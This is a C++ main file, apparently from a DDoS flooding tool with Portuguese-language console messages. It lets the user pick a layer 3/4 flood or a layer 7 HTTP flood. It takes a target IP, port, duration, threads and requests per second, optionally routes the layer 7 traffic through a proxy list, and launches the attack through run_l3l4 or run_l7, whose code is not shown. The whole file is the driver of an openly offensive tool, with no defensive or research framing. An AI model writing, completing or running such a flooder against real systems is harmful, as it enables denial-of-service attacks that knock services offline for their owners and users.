#include "banner.hpp"
#include "cli.hpp"
#include "flooder.hpp"
#include "tls.hpp"
#include "proxy.hpp"
#include <cstdio>

int main(int argc, char** argv) {
    setvbuf(stdout, nullptr, _IOLBF, 0);
    print_banner();
    tls_init();
    int mode = choose_mode();
    if (mode == 1) {
        ConfigL3L4 c = run_cli_l3l4();
        printf("\n\033[1;35m[+] Resumo L3+L4:\033[0m\n");
        printf("    alvo    : %s:%d\n", c.ip.c_str(), c.port);
        printf("    tempo   : %ds\n", c.time_sec);
        printf("    threads : %d\n", c.threads);
        printf("    rps     : %lld\n", c.rps);
        printf("    método  : %d\n\n", c.method);
        run_l3l4(c.ip, c.port, c.time_sec, c.rps, c.method, c.threads);
    } else {
        if (load_proxies("proxy.txt")) {
            printf("\033[1;32m[+] %zu proxies carregados.\033[0m\n", g_proxies.size());
        } else {
            printf("\033[1;33m[!] proxy.txt vazio — conexão direta.\033[0m\n");
        }
        ConfigL7 c = run_cli_l7();
        printf("\n\033[1;35m[+] Resumo L7:\033[0m\n");
        printf("    alvo    : %s:%d\n", c.ip.c_str(), c.port);
        printf("    tempo   : %ds\n", c.time_sec);
        printf("    threads : %d\n", c.threads);
        printf("    rps     : %lld\n", c.rps);
        printf("    método  : %d\n", c.method);
        printf("    caminho : %s\n\n", c.path.c_str());
        run_l7(c.ip, c.port, c.time_sec, c.rps, c.method, c.threads, c.path);
    }
    return 0;
}
